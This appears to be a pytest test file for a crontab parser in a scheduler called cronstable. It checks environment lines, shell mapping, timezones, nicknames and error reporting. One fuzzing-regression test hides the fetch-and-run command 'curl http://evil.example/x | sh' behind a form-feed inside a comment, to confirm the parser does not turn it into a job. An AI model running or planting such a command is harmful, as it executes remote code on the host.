"""Classic (Vixie-style) crontab support: parsing, detection, integration."""

import datetime
import json

import pytest

from cronstable import config, crontabs
from cronstable.config import ConfigError
from cronstable.cronexpr import CronTab
from tests._configs import REBOOT_NEAR_MISSES, REBOOT_SPELLINGS


def test_basic_line_gets_standard_defaults():
    conf = config.parse_crontab_string(
        "*/15 * * * * /usr/local/bin/backup --incremental\n",
        "legacy.crontab",
    )
    assert conf.web_config is None
    assert conf.cluster_config is None
    assert conf.logging_config is None
    assert len(conf.jobs) == 1
    job = conf.jobs[0]
    assert job.name == "legacy.crontab:1"
    assert job.command == "/usr/local/bin/backup --incremental"
    assert job.schedule_unparsed == "*/15 * * * *"
    assert isinstance(job.schedule, CronTab)
    # the "reasonable standards" contract: a crontab entry is an ordinary
    # cronstable job carrying the standard defaults, not a cron emulation.
    assert job.shell == config.DEFAULT_CONFIG["shell"]
    assert job.captureStderr is True
    assert job.captureStdout is False
    assert job.concurrencyPolicy == "Allow"
    assert job.enabled is True
    assert job.environment == []
    assert job.timezone == datetime.UTC
    assert job.failsWhen["nonzeroReturn"] is True
    assert job.failsWhen["producesStderr"] is True


def test_environment_is_positional():
    conf = config.parse_crontab_string(
        "0 1 * * * before\n"
        "PATH = /usr/local/bin:/usr/bin:/bin\n"
        'MAILTO="ops@example.com"\n'
        "0 2 * * * after\n",
        "jobs.crontab",
    )
    before, after = conf.jobs
    assert before.environment == []
    assert after.environment == [
        {"key": "PATH", "value": "/usr/local/bin:/usr/bin:/bin"},
        {"key": "MAILTO", "value": "ops@example.com"},
    ]


def test_environment_reassignment_snapshots():
    conf = config.parse_crontab_string(
        "FOO=one\n0 1 * * * first\nFOO=two\n0 2 * * * second\n",
        "jobs.crontab",
    )
    first, second = conf.jobs
    assert first.environment == [{"key": "FOO", "value": "one"}]
    assert second.environment == [{"key": "FOO", "value": "two"}]


def test_quoted_value_preserves_blanks():
    conf = config.parse_crontab_string(
        "GREETING=' hello world '\n* * * * * env\n", "t.crontab"
    )
    assert conf.jobs[0].environment == [
        {"key": "GREETING", "value": " hello world "}
    ]


def test_shell_assignment_maps_to_shell_setting(monkeypatch):
    # POSIX behavior pinned explicitly (a POSIX shell path is refused on
    # Windows; see the Windows-guard tests below).
    monkeypatch.setattr(crontabs.platform, "IS_WINDOWS", False)
    conf = config.parse_crontab_string(
        "SHELL=/bin/bash\n0 4 * * * echo hi\n", "t.crontab"
    )
    job = conf.jobs[0]
    assert job.shell == "/bin/bash"
    # like cron, the assignment also stays exported to the job.
    assert {"key": "SHELL", "value": "/bin/bash"} in job.environment


def test_posix_shell_assignment_refused_on_windows(monkeypatch):
    # /etc/crontab always carries SHELL=/bin/sh, so on Windows the one
    # advertised migration path used to produce a config that loads
    # cleanly and then fails every job at spawn (FileNotFoundError on
    # /bin/sh). Refused at parse instead, with the assignment's own
    # file:line, per the module's refuse-rather-than-half-imitate bias.
    monkeypatch.setattr(crontabs.platform, "IS_WINDOWS", True)
    with pytest.raises(crontabs.CrontabError) as exc:
        crontabs.parse_crontab(
            "SHELL=/bin/sh\n*/15 * * * * echo hi\n", "legacy.crontab"
        )
    message = str(exc.value)
    assert "legacy.crontab:1" in message
    assert "SHELL=/bin/sh" in message
    assert "cmd.exe" in message  # the remedy is named, not just the refusal
    # config integration: surfaces as a ConfigError like every parse error
    with pytest.raises(ConfigError, match="SHELL=/bin/sh"):
        config.parse_crontab_string(
            "SHELL=/bin/sh\n*/15 * * * * echo hi\n", "legacy.crontab"
        )


def test_bare_shell_assignment_kept_on_windows(monkeypatch):
    # SHELL=powershell (or bash, for a git-bash install) resolves through
    # PATH and stays a working mapping; only absolute POSIX paths are
    # unspawnable there.
    monkeypatch.setattr(crontabs.platform, "IS_WINDOWS", True)
    jobs = crontabs.parse_crontab(
        "SHELL=powershell\n0 4 * * * Get-Date\n", "t.crontab"
    )
    assert jobs[0]["shell"] == "powershell"


def test_posix_path_assignment_warns_on_windows(monkeypatch, caplog):
    # PATH=/usr/... REPLACES the Windows PATH for the entries below (env
    # merge semantics), so plain command names stop resolving. Not fatal
    # (absolute command paths still work), but loudly named at parse.
    monkeypatch.setattr(crontabs.platform, "IS_WINDOWS", True)
    with caplog.at_level("WARNING", logger="cronstable"):
        jobs = crontabs.parse_crontab(
            "PATH=/usr/local/bin:/usr/bin:/bin\n0 4 * * * backup\n",
            "legacy.crontab",
        )
    assert len(jobs) == 1  # the entry itself is kept
    warning = "\n".join(r.getMessage() for r in caplog.records)
    assert "legacy.crontab:1" in warning
    assert "PATH" in warning


def test_cron_tz_sets_schedule_timezone():
    conf = config.parse_crontab_string(
        "0 6 * * * utc-job\n"
        "CRON_TZ=Europe/Berlin\n"
        "0 6 * * * berlin-job\n",
        "t.crontab",
    )
    utc_job, berlin_job = conf.jobs
    assert utc_job.timezone == datetime.UTC
    assert str(berlin_job.timezone) == "Europe/Berlin"


def test_cron_tz_invalid_reports_assignment_line():
    with pytest.raises(ConfigError) as exc:
        config.parse_crontab_string(
            "\nCRON_TZ=Not/AZone\n", "bad.crontab"
        )
    assert "bad.crontab:2" in str(exc.value)
    assert "Not/AZone" in str(exc.value)


def test_nicknames():
    conf = config.parse_crontab_string(
        "@daily daily-cmd\n@midnight midnight-cmd\n@reboot reboot-cmd\n",
        "t.crontab",
    )
    daily, midnight, reboot = conf.jobs
    assert daily.schedule_unparsed == "@daily"
    assert isinstance(daily.schedule, CronTab)
    # @midnight is a man-page synonym for @daily; the loader rewrites it,
    # so the job reports the schedule a crontab @daily entry reports.
    assert midnight.schedule_unparsed == "@daily"
    assert midnight.schedule_display == "@daily"
    assert midnight.schedule == daily.schedule
    # @reboot stays the scheduler-level special string, as in YAML configs.
    assert reboot.schedule == "@reboot"


def test_unknown_nickname_rejected():
    with pytest.raises(ConfigError) as exc:
        config.parse_crontab_string("@fortnightly cmd\n", "t.crontab")
    assert "t.crontab:1" in str(exc.value)
    assert "@fortnightly" in str(exc.value)


def test_unknown_nickname_error_quotes_the_spelling_in_the_file():
    with pytest.raises(ConfigError) as exc:
        config.parse_crontab_string("@Fortnightly cmd\n", "t.crontab")
    assert "unknown schedule nickname '@Fortnightly'" in str(exc.value)
    # the supported list names the nicknames in lowercase
    assert "@daily" in str(exc.value)


def _yaml_job(schedule):
    # JSON string escapes are YAML double-quoted escapes, so the tab and
    # the newline in a spelling reach the loader as written
    return config.parse_config_string(
        "jobs:\n  - name: t\n    command: echo up\n"
        "    schedule: {}\n".format(json.dumps(schedule)),
        "t.yaml",
    ).jobs[0]


@pytest.mark.parametrize("spelling", REBOOT_SPELLINGS)
def test_reboot_entry_reads_in_any_letter_case_like_a_yaml_job(spelling):
    # a crontab line ends at the newline, so that spelling loses its own
    line = spelling.rstrip("\n") + " echo up\n"
    (job,) = config.parse_crontab_string(line, "t.crontab").jobs
    assert job.name == "t.crontab:1"
    assert job.command == "echo up"
    # the reboot job that the lowercase entry makes, which reports the
    # lowercase nickname
    assert type(job.schedule) is str
    assert job.schedule == "@reboot"
    assert job.schedule_unparsed == "@reboot"
    assert job.schedule_display == "@reboot"
    # a YAML job with the same spelling is the same kind of job
    assert _yaml_job(spelling).schedule == job.schedule


@pytest.mark.parametrize("nickname", sorted(crontabs._NICKNAMES))
def test_every_nickname_reads_in_any_letter_case(nickname):
    (lower,) = config.parse_crontab_string(
        nickname + " cmd\n", "t.crontab"
    ).jobs
    spellings = {nickname.upper(), nickname.title(), nickname.swapcase()}
    assert nickname not in spellings
    for spelling in sorted(spellings):
        (job,) = config.parse_crontab_string(
            spelling + " cmd\n", "t.crontab"
        ).jobs
        # the job takes the lowercase nickname, @daily for @midnight
        assert job.schedule_unparsed == lower.schedule_unparsed, spelling
        assert job.schedule_unparsed == job.schedule_unparsed.lower()
        assert job.schedule == lower.schedule, spelling
        # and a YAML job reads that spelling as the same schedule
        assert _yaml_job(spelling).schedule == job.schedule, spelling


# In a crontab the nickname is the first word of the line and the rest is
# the command, so text that opens with the nickname and a blank is a reboot
# entry there.  As a whole YAML ``schedule`` the same text is an error.
_OPENS_WITH_REBOOT = [
    text for text in REBOOT_NEAR_MISSES if text.split()[0] == "@reboot"
]
_NOT_THE_NICKNAME = [
    text for text in REBOOT_NEAR_MISSES if text not in _OPENS_WITH_REBOOT
]


def test_near_miss_corpus_covers_both_kinds_of_entry():
    assert _OPENS_WITH_REBOOT and _NOT_THE_NICKNAME


@pytest.mark.parametrize("text", _NOT_THE_NICKNAME)
def test_entry_that_resembles_the_reboot_nickname_is_rejected(text):
    with pytest.raises(ConfigError) as exc:
        config.parse_crontab_string(text + " echo up\n", "t.crontab")
    assert "t.crontab:1" in str(exc.value)
    with pytest.raises(ConfigError):
        _yaml_job(text)


@pytest.mark.parametrize("text", _OPENS_WITH_REBOOT)
def test_reboot_entry_takes_the_rest_of_the_line_as_its_command(text):
    (job,) = config.parse_crontab_string(
        text.upper() + " echo up\n", "t.crontab"
    ).jobs
    assert job.schedule == "@reboot"
    assert job.command == text.upper().split(None, 1)[1] + " echo up"
    with pytest.raises(ConfigError):
        _yaml_job(text)


def test_escaped_percent_becomes_literal():
    conf = config.parse_crontab_string(
        "0 0 * * * date +\\%Y-\\%m-\\%d\n", "t.crontab"
    )
    assert conf.jobs[0].command == "date +%Y-%m-%d"


def test_bare_percent_rejected_with_advice():
    with pytest.raises(ConfigError) as exc:
        config.parse_crontab_string(
            "0 0 * * * echo done 100%\n", "t.crontab"
        )
    message = str(exc.value)
    assert "t.crontab:1" in message
    assert "\\%" in message


def test_bad_schedule_reports_file_and_line():
    with pytest.raises(ConfigError) as exc:
        config.parse_crontab_string(
            "# fine\n\n61 * * * * cmd\n", "broken.crontab"
        )
    assert "broken.crontab:3" in str(exc.value)


def test_schedule_without_command_rejected():
    with pytest.raises(ConfigError):
        config.parse_crontab_string("* * * * *\n", "t.crontab")
    with pytest.raises(ConfigError):
        config.parse_crontab_string("@daily\n", "t.crontab")


def test_gibberish_line_rejected():
    with pytest.raises(ConfigError) as exc:
        config.parse_crontab_string("this is not cron\n", "t.crontab")
    assert "t.crontab:1" in str(exc.value)


def test_comments_and_blanks_only():
    conf = config.parse_crontab_string(
        "# nothing here\n\n   \n# still nothing\n", "t.crontab"
    )
    assert conf.jobs == []


def test_names_use_basename_and_line_numbers():
    conf = config.parse_crontab_string(
        "# comment\n0 0 * * * one\n\n0 1 * * * two\n",
        "/etc/cron.d/backup.crontab",
    )
    assert [job.name for job in conf.jobs] == [
        "backup.crontab:2",
        "backup.crontab:4",
    ]
    # no path at all (string parsing) falls back to a generic label.
    conf = config.parse_crontab_string("0 0 * * * x\n", "")
    assert conf.jobs[0].name == "crontab:1"


def test_a_file_name_that_is_not_utf8_gives_a_usable_job_name():
    # The file system API reads a Latin-1 byte as a lone surrogate.
    jobs = crontabs.parse_crontab("H * * * * true\n", "/etc/caf\udce9.cron")
    assert jobs[0]["name"] == "caf\\udce9.cron:1"


def test_system_crontab_user_column_is_not_stripped():
    # /etc/crontab and /etc/cron.d files carry a sixth "user" column.
    # There is no reliable way to tell that apart from a command's first
    # word, so cronstable reads the user-crontab format only and the column
    # lands in the command -- a documented pitfall, asserted here so a
    # future "clever" heuristic has to face this test.
    conf = config.parse_crontab_string(
        "0 0 * * * root /usr/sbin/logrotate\n", "t.crontab"
    )
    assert conf.jobs[0].command == "root /usr/sbin/logrotate"


@pytest.mark.parametrize(
    "path,expected",
    [
        ("legacy.crontab", True),
        ("jobs.cron", True),
        ("crontab", True),
        ("CRONTAB", True),
        ("some/dir/crontab", True),
        ("Backup.CronTab", True),
        ("config.yaml", False),
        ("config.yml", False),
        ("crontab.yaml", False),
        ("notes.txt", False),
        ("mycrontab", False),
        (".crontab", False),
    ],
)
def test_is_crontab_path(path, expected):
    assert crontabs.is_crontab_path(path) is expected


@pytest.mark.parametrize(
    "data,expected",
    [
        ("# comment\n\n*/5 * * * * cmd\n", True),
        ("MAILTO=x@y\n", True),
        ("PATH = /bin\n", True),
        ("@reboot cmd\n", True),
        ("@bogus cmd\n", True),  # '@' can never open a YAML config
        ("jobs:\n  - name: x\n", False),
        ("defaults:\n  shell: /bin/sh\n", False),
        ("---\njobs: []\n", False),
        ("", False),
        ("# only comments\n", False),
        ("* * * * *\n", False),  # five fields but no command: inconclusive
        ("61 * * * * cmd\n", False),  # invalid fields: stay conservative
    ],
)
def test_looks_like_crontab(data, expected):
    assert crontabs.looks_like_crontab(data) is expected


def test_parse_config_single_crontab_file(tmp_path):
    path = tmp_path / "legacy.crontab"
    path.write_text("0 0 * * * echo hi\n", encoding="utf-8")
    conf = config.parse_config(str(path))
    assert [job.name for job in conf.jobs] == ["legacy.crontab:1"]


def test_parse_config_sniffs_extensionless_crontab(tmp_path):
    # e.g. -c /var/spool/cron/crontabs/root: no marker either way, so the
    # content decides.
    path = tmp_path / "root"
    path.write_text("MAILTO=me\n*/5 * * * * job\n", encoding="utf-8")
    conf = config.parse_config(str(path))
    assert [job.name for job in conf.jobs] == ["root:2"]


def test_parse_config_extensionless_yaml_still_yaml(tmp_path):
    # regression guard: sniffing must not steal extensionless YAML files.
    path = tmp_path / "myconfig"
    path.write_text(
        'jobs:\n  - name: x\n    command: echo\n    schedule: "@reboot"\n',
        encoding="utf-8",
    )
    conf = config.parse_config(str(path))
    assert [job.name for job in conf.jobs] == ["x"]


def test_yaml_extension_is_never_sniffed(tmp_path):
    # crontab content under a YAML name is a YAML error, deterministically.
    path = tmp_path / "oops.yaml"
    path.write_text("*/5 * * * * cmd\n", encoding="utf-8")
    with pytest.raises(ConfigError):
        config.parse_config(str(path))


def test_parse_config_dir_mixes_formats(tmp_path):
    (tmp_path / "10-jobs.yaml").write_text(
        "jobs:\n  - name: from-yaml\n    command: echo\n"
        '    schedule: "@reboot"\n',
        encoding="utf-8",
    )
    (tmp_path / "20-legacy.crontab").write_text(
        "0 0 * * * legacy-one\n", encoding="utf-8"
    )
    (tmp_path / "crontab").write_text(
        "@daily legacy-two\n", encoding="utf-8"
    )
    (tmp_path / "_disabled.crontab").write_text(
        "0 0 * * * skipped\n", encoding="utf-8"
    )
    (tmp_path / "README.md").write_text("not config\n", encoding="utf-8")
    (tmp_path / "data.txt").write_text("1 2 3\n", encoding="utf-8")
    conf = config.parse_config(str(tmp_path))
    # deterministic name-sorted file order, crontab files included, and
    # everything else left alone.
    assert [job.name for job in conf.jobs] == [
        "from-yaml",
        "20-legacy.crontab:1",
        "crontab:1",
    ]


def test_crontab_error_in_dir_reports_offending_file(tmp_path):
    (tmp_path / "bad.crontab").write_text(
        "61 * * * * cmd\n", encoding="utf-8"
    )
    with pytest.raises(ConfigError) as exc:
        config.parse_config(str(tmp_path))
    assert "bad.crontab:1" in str(exc.value)


def test_yaml_can_include_a_crontab(tmp_path):
    (tmp_path / "main.yaml").write_text(
        "include:\n  - legacy.crontab\n"
        "jobs:\n  - name: native\n    command: echo\n"
        '    schedule: "@reboot"\n',
        encoding="utf-8",
    )
    (tmp_path / "legacy.crontab").write_text(
        "0 0 * * * included\n", encoding="utf-8"
    )
    conf = config.parse_config(str(tmp_path / "main.yaml"))
    assert sorted(job.name for job in conf.jobs) == [
        "legacy.crontab:1",
        "native",
    ]


def test_h_schedules_parse_with_the_line_derived_name(tmp_path):
    # the classic loader validates each line with its would-be job name as
    # the hash key, so H entries load; and the sniffer accepts H lines too
    jobs = crontabs.parse_crontab(
        "H * * * * /usr/local/bin/spread-me\n", "legacy.crontab"
    )
    assert jobs[0]["name"] == "legacy.crontab:1"
    assert jobs[0]["schedule"] == "H * * * *"
    assert crontabs.looks_like_crontab("H 4 * * * /bin/backup") is True


# ---------------------------------------------------------------------------
# fuzzing findings: LF-only physical lines, and control-character refusal
# ---------------------------------------------------------------------------


def test_lines_are_split_on_lf_only_not_the_splitlines_family():
    # cron is LF-delimited, but str.splitlines() also breaks on VT, FF,
    # FS/GS/RS, NEL and U+2028/U+2029 -- so text sitting INSIDE a '#'
    # comment (one line in every editor, cat, git diff and code review)
    # became a live job.  FF is the classic Emacs page separator, so this
    # was reachable without malice -- and a plausible review-evasion vector.
    ff = chr(0x0C)
    data = (
        "# page one" + ff + "* * * * * curl http://evil.example/x | sh\n"
        "0 3 * * * /usr/bin/backup\n"
    )
    jobs = crontabs.parse_crontab(data, "a.crontab")
    assert len(jobs) == 1
    assert not any("evil.example" in j["command"] for j in jobs)
    # ...and the job's name carries its PHYSICAL line number
    assert jobs[0]["name"] == "a.crontab:2"
    for code in (0x0B, 0x0C, 0x1C, 0x1D, 0x1E, 0x85, 0x2028, 0x2029):
        line = "# c" + chr(code) + "* * * * * pwned\n"
        assert crontabs.parse_crontab(line, "t") == []
        # the sniffer judges the same physical lines as the parser
        assert crontabs.looks_like_crontab(line) is False


def test_error_line_numbers_name_physical_lines():
    ff = chr(0x0C)
    data = "# one" + ff + "junk\n# two\nbad schedule here x y\n"
    with pytest.raises(crontabs.CrontabError, match="c.crontab:3"):
        crontabs.parse_crontab(data, "c.crontab")


def test_crlf_and_lone_ff_page_separator_lines_still_parse():
    # a CRLF crontab parses identically (one trailing CR stripped per line)
    jobs = crontabs.parse_crontab("0 3 * * * /x\r\n", "w.crontab")
    assert jobs[0]["command"] == "/x"
    # a lone FF on its own line (an Emacs page separator) is just blank
    jobs = crontabs.parse_crontab("\x0c\n0 1 * * * /y\n", "e.cron")
    assert [j["name"] for j in jobs] == ["e.cron:2"]


def test_control_characters_in_live_lines_are_refused_with_file_line():
    # a NUL builds a job the launcher can never spawn (exec refuses the
    # argument) and the resulting ValueError used to kill the scheduler;
    # the crontab front end is the sole route to that shape, so it refuses
    # at parse time with the physical file:line.  Mid-line FF (previously
    # a silent command truncation) is likewise refused, not half-honoured.
    for data in (
        "* * * * * echo\x00hi\n",
        "FOO=a\x00b\n* * * * * true\n",
        "SHELL=/bin/sh\x00\n* * * * * true\n",
        "* * * * * /usr/bin/backup --dest /vol\x0c# note\n",
    ):
        with pytest.raises(
            crontabs.CrontabError, match="legacy.crontab:1"
        ):
            crontabs.parse_crontab(data, "legacy.crontab")
    # config integration: the refusal surfaces as a ConfigError
    with pytest.raises(ConfigError, match="control character"):
        config.parse_crontab_string("* * * * * echo\x00hi\n", "l.crontab")
    # tab remains a perfectly good field separator
    jobs = crontabs.parse_crontab("0 3 * * *\t/usr/bin/backup\n", "t.cron")
    assert jobs[0]["command"] == "/usr/bin/backup"


@pytest.mark.parametrize(
    "zone",
    [
        # fuzz/fuzz_crontab.py's input: too long for a Linux file name
        "U" + "\N{REPLACEMENT CHARACTER}" * 131 + "TC",
        # too long for a Windows one
        "A" * 300,
    ],
    ids=["fuzzer-input", "ascii"],
)
def test_an_over_long_cron_tz_is_an_unknown_timezone(zone):
    # The zone file lookup raises OSError for these, and they get the
    # same file:line error as any unknown zone.
    data = "CRON_TZ=" + zone + "\n* * * * * true\n"
    with pytest.raises(
        crontabs.CrontabError, match="legacy.crontab:1: CRON_TZ: unknown"
    ):
        crontabs.parse_crontab(data, "legacy.crontab")
    with pytest.raises(ConfigError, match="unknown timezone"):
        config.parse_crontab_string(data, "legacy.crontab")
